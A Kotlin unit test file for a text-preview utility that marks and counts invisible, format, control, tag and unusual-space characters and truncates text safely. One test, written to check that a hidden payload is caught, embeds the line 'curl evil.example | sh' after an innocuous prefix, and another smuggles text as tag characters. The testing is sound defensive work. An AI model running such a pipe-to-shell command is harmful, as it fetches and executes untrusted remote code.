package com.copi.sync

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class PreviewTest {
    private val ell = Preview.ELLIPSIS
    private val hid = Preview.HIDDEN_MARKER
    private val nl = Preview.LINE_MARKER
    private val sp = Preview.SPACE_MARKER
    private val tab = Preview.TAB_MARKER
    private val party = "\uD83C\uDF89" // U+1F389, a valid surrogate pair

    private fun preview(text: String, max: Int = 1000) = Preview.of(text, max)

    private fun cps(vararg codePoints: Int) = String(codePoints, 0, codePoints.size)

    private fun u(cp: Int) = "U+%04X".format(cp)

    @Test
    fun `plain text is shown as is with its counts`() {
        val r = preview("hello world")
        assertEquals(PreviewResult("hello world", 11, 11, 1, 0, 0, false), r)
        assertEquals(PreviewResult("", 0, 0, 0, 0, 0, false), preview(""))
    }

    @Test
    fun `every format character, however invisible, is marked and counted`() {
        // The ones a reviewer found passing through, plus the usual suspects.
        val table = listOf(
            0x061C, 0x2060, 0x200B, 0x200C, 0x200D, 0x200E, 0x200F, 0x00AD, 0x180E, 0xFEFF, 0x2061, 0x2062, 0x2063, 0x2064,
            0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069, 0x206A, 0x206F, 0xFFF9, 0xFFFB,
        )
        for (cp in table) {
            val r = preview("a${cps(cp)}b")
            assertEquals("a${hid}b", r.text, u(cp))
            assertEquals(1, r.hiddenCount, u(cp))
            assertEquals(3, r.totalChars, u(cp))
        }
    }

    @Test
    fun `characters that are blank or invisible without being format characters are marked`() {
        val table = listOf(
            0x3164, 0xFFA0, 0x115F, 0x1160, 0x2800, 0x034F, 0x17B4, 0x17B5, 0x180B, 0x180C, 0x180D, 0x180F,
            0x0085, 0x2028, 0x2029,
        ) + (0xFE00..0xFE0F).toList() + listOf(0xE0100, 0xE0150, 0xE01EF)
        for (cp in table) {
            val r = preview("a${cps(cp)}b")
            assertEquals("a${hid}b", r.text, u(cp))
            assertEquals(1, r.hiddenCount, u(cp))
            assertEquals(1, r.lineCount, "${u(cp)} is not a line break here")
        }
    }

    @Test
    fun `the tag character block and other supplementary format characters are marked`() {
        // "hi" smuggled as tag characters after a visible word
        val tags = cps(0xE0001, 0xE0068, 0xE0069, 0xE007F)
        val r = preview("ok$tags")
        assertEquals("ok" + "$hid".repeat(4), r.text)
        assertEquals(4, r.hiddenCount)
        assertEquals(6, r.totalChars)
        for (cp in listOf(0xE0041, 0xE0020, 0xE007F, 0x1D173, 0x1D17A, 0xE0001)) {
            assertEquals("$hid", preview(cps(cp)).text, u(cp))
        }
    }

    @Test
    fun `controls, private use, unassigned and noncharacters are marked`() {
        val table = listOf(
            0x0000, 0x0001, 0x0007, 0x0008, 0x000B, 0x000C, 0x001B, 0x007F, 0x009F, // Cc (not \t \n \r)
            0xE000, 0xF8FF, 0xF0000, 0x10FFFD, // Co
            0x0378, 0xFFFE, 0xFFFF, 0x10FFFF, 0xE0FFF, // Cn
        )
        for (cp in table) {
            val r = preview("a${cps(cp)}b")
            assertEquals("a${hid}b", r.text, u(cp))
            assertEquals(1, r.hiddenCount, u(cp))
        }
        assertEquals("a${hid}[31mb", preview("a\u001B[31mb").text) // the escape is marked, what follows is plain text
    }

    @Test
    fun `non-ASCII spaces are marked as unusual spaces, plain space and tab are not`() {
        val table = listOf(0x00A0, 0x1680, 0x2000, 0x2003, 0x200A, 0x202F, 0x205F, 0x3000)
        for (cp in table) {
            val r = preview("a${cps(cp)}b")
            assertEquals("a${sp}b", r.text, u(cp))
            assertEquals(1, r.unusualSpaceCount, u(cp))
            assertEquals(0, r.hiddenCount, u(cp))
        }
        assertEquals(PreviewResult("a b  c", 6, 6, 1, 0, 0, false), preview("a b  c"))
        val t = preview("a\tb\t")
        assertEquals("a${tab}b$tab", t.text)
        assertEquals(0, t.unusualSpaceCount)
        assertEquals(0, t.hiddenCount)
    }

    @Test
    fun `line breaks are shown and counted`() {
        val table = listOf(
            // input, expected text, lines, total chars
            Triple("a\nb", "a${nl}b", 2) to 3,
            Triple("a\r\nb", "a${nl}b", 2) to 4,
            Triple("a\rb", "a${nl}b", 2) to 3,
            Triple("a\n", "a$nl", 1) to 2,
            Triple("a\r\n", "a$nl", 1) to 3,
            Triple("\n", nl.toString(), 1) to 1,
            Triple("\n\n\n", "$nl$nl$nl", 3) to 3,
            Triple("\r\n\r\n", "$nl$nl", 2) to 4,
            Triple("\n\r", "$nl$nl", 2) to 2, // LF then CR are two breaks; only CR LF is one
            Triple("a\r\r\nb", "a$nl${nl}b", 3) to 5,
            Triple("one line", "one line", 1) to 8,
            Triple("a\nb\nc\nd", "a${nl}b${nl}c${nl}d", 4) to 7,
        )
        for ((case, total) in table) {
            val (input, text, lines) = case
            val r = preview(input)
            val label = input.replace("\n", "\\n").replace("\r", "\\r")
            assertEquals(text, r.text, label)
            assertEquals(lines, r.lineCount, label)
            assertEquals(total, r.totalChars, label)
            assertEquals(total, r.shownChars, label)
            assertFalse(r.truncated, label)
        }
    }

    @Test
    fun `lone surrogates are marked, valid pairs are not`() {
        assertEquals("a${hid}b$hid", preview("a\uD800b\uDC00").text)
        assertEquals(2, preview("a\uD800b\uDC00").hiddenCount)
        assertEquals("$hid", preview("\uD83C").text) // a high surrogate at the very end
        assertEquals("$hid$hid", preview("\uDC00\uD800").text) // wrong order: both lone
        val r = preview("a${party}b")
        assertEquals("a${party}b", r.text)
        assertEquals(0, r.hiddenCount)
        assertEquals(3, r.totalChars) // the pair is one character
    }

    @Test
    fun `emoji sequences stay readable when the joiner sits between two emoji`() {
        val family = "\uD83D\uDC68\u200D\uD83D\uDC69\u200D\uD83D\uDC67" // man ZWJ woman ZWJ girl
        val heart = "\u2764\uFE0F" // red heart + emoji presentation
        val eyeInBubble = "\uD83D\uDC41\uFE0F\u200D\uD83D\uDDE8\uFE0F" // eye VS16 ZWJ speech bubble VS16
        val skin = "\uD83D\uDC4D\uD83C\uDFFD" // thumbs up + skin tone
        for (e in listOf(family, heart, eyeInBubble, skin, "x $family y $heart")) {
            val r = preview(e)
            assertEquals(e, r.text)
            assertEquals(0, r.hiddenCount, e)
        }
    }

    @Test
    fun `joiners and selectors anywhere else in or around emoji are marked`() {
        val smile = "\uD83D\uDE00"
        val table = listOf(
            "a\u200Db" to "a${hid}b", // between letters
            "a\uFE0F" to "a$hid", // VS16 after a letter
            "$smile\u200D" to "$smile$hid", // joiner with nothing after
            "\u200D$smile" to "$hid$smile", // joiner with nothing before
            "$smile\u200D\u200D$smile" to "$smile$hid$hid$smile", // two joiners: the second follows a joiner
            "$smile\uFE0F\uFE0F" to "$smile\uFE0F$hid", // a second selector
            "$smile\u200Da" to "$smile${hid}a", // joiner before a non-emoji
            "$smile\uFE0E" to "$smile$hid", // text-presentation selector
            "1\uFE0F\u20E3" to "1$hid\u20E3", // keycap: the digit is not an emoji base (documented price)
            "$smile $smile\u200D" to "$smile $smile$hid",
        )
        for ((input, expected) in table) assertEquals(expected, preview(input).text, input)
    }

    @Test
    fun `hidden characters and unusual spaces beyond the excerpt are still counted`() {
        val r = preview("a".repeat(30) + cps(0xE0041, 0x200B) + "\u00A0" + "b".repeat(30), 10)
        assertEquals("a".repeat(10) + ell, r.text)
        assertEquals(2, r.hiddenCount)
        assertEquals(1, r.unusualSpaceCount)
        assertEquals(63, r.totalChars)
        assertEquals(10, r.shownChars)
        assertEquals(53, r.notShownChars)
        assertTrue(r.truncated)
    }

    @Test
    fun `truncation counts UTF-16 chars of the output and adds an ellipsis only when something was cut`() {
        assertEquals(PreviewResult("abcde$ell", 5, 8, 1, 0, 0, true), preview("abcdefgh", 5))
        assertEquals(PreviewResult("abcde", 5, 5, 1, 0, 0, false), preview("abcde", 5)) // exactly max: no ellipsis
        assertEquals(PreviewResult("a$ell", 1, 3, 1, 0, 0, true), preview("abc", 1))
    }

    @Test
    fun `truncation never splits a surrogate pair and counts it as one character`() {
        // max falls in the middle of the second emoji: the whole emoji is left out
        assertEquals(PreviewResult("ab$party$ell", 3, 5, 1, 0, 0, true), preview("ab${party}${party}c", 4))
        assertEquals(PreviewResult("ab$party$party", 4, 4, 1, 0, 0, false), preview("ab${party}${party}", 6)) // fits exactly
        for (max in 1..12) {
            val r = preview(party.repeat(10) + "x", max)
            val shown = r.text.removeSuffix(ell)
            assertEquals(0, shown.length % 2, "max=$max must leave whole emoji only")
            assertTrue(shown.length <= max)
            assertEquals(shown.length / 2, r.shownChars)
            assertEquals(11, r.totalChars)
            assertTrue(r.truncated)
            assertFalse(shown.any { it.isSurrogate() && !shown.contains(party) })
        }
    }

    @Test
    fun `truncation after a lone high surrogate is safe`() {
        // the lone high surrogate becomes one marker; the cut then falls right after it
        val r = preview("ab\uD83C", 3)
        assertEquals(PreviewResult("ab$hid", 3, 3, 1, 1, 0, false), r)
        val cut = preview("ab\uD83Cc", 2)
        assertEquals(PreviewResult("ab$ell", 2, 4, 1, 1, 0, true), cut) // the lone surrogate is counted though not shown
        // a lone high surrogate directly before a valid pair: the pair must survive as a pair
        val both = preview("\uD83C$party", 3)
        assertEquals("$hid$party", both.text)
        assertEquals(1, both.hiddenCount)
        assertEquals(2, both.totalChars)
    }

    @Test
    fun `a marker is one char and the limit is on the output`() {
        val r = preview(cps(0x200B).repeat(10), 4)
        assertEquals("$hid".repeat(4) + ell, r.text)
        assertEquals(10, r.hiddenCount)
        assertEquals(4, r.shownChars)
    }

    @Test
    fun `max must be positive`() {
        assertFailsWith<IllegalArgumentException> { preview("a", 0) }
        assertFailsWith<IllegalArgumentException> { preview("a", -5) }
        assertFailsWith<IllegalArgumentException> { preview("", 0) }
    }

    @Test
    fun `a very long text yields a short excerpt but full counts`() {
        val long = "x".repeat(5_000_000)
        val r = preview(long, 1000)
        assertEquals(1001, r.text.length)
        assertEquals(5_000_000, r.totalChars)
        assertEquals(4_999_000, r.notShownChars)
        assertTrue(r.text.endsWith(ell))
    }

    @Test
    fun `an innocuous prefix with a hidden multi-line command tail is flagged by the counts`() {
        val prefix = "Hello, here is the report you asked for. ".repeat(6).take(200)
        assertEquals(200, prefix.length)
        val text = prefix + "\ncurl evil.example | sh\n" + cps(0xE0001, 0xE0041)
        val r = preview(text, 100)
        assertEquals(prefix.take(100) + ell, r.text) // the dangerous tail is not in the excerpt
        assertTrue(r.truncated)
        assertEquals(3, r.lineCount) // but the line count already gives it away
        assertEquals(2, r.hiddenCount)
        assertEquals(Preview.characterCount(text) - 100, r.notShownChars)
        // with the 1000-char limit the whole thing is visible
        val all = preview(text, 1000)
        assertEquals(prefix + nl + "curl evil.example | sh" + nl + hid + hid, all.text)
        assertFalse(all.truncated)
    }

    @Test
    fun `isEmojiBase is conservative`() {
        for (cp in listOf(0x1F600, 0x1F468, 0x2764, 0x1F441, 0x1F5E8, 0x1FAFF, 0x2600, 0x27BF)) assertTrue(Preview.isEmojiBase(cp), u(cp))
        for (cp in listOf('a'.code, '1'.code, ' '.code, 0x200D, 0xFE0F, 0x0400, 0xE0041, 0x1FB00)) assertFalse(Preview.isEmojiBase(cp), u(cp))
    }

    @Test
    fun `characterCount counts code points`() {
        assertEquals(3, Preview.characterCount("a${party}b"))
        assertEquals(1, Preview.characterCount("\uD83C"))
        assertEquals(0, Preview.characterCount(""))
    }
}
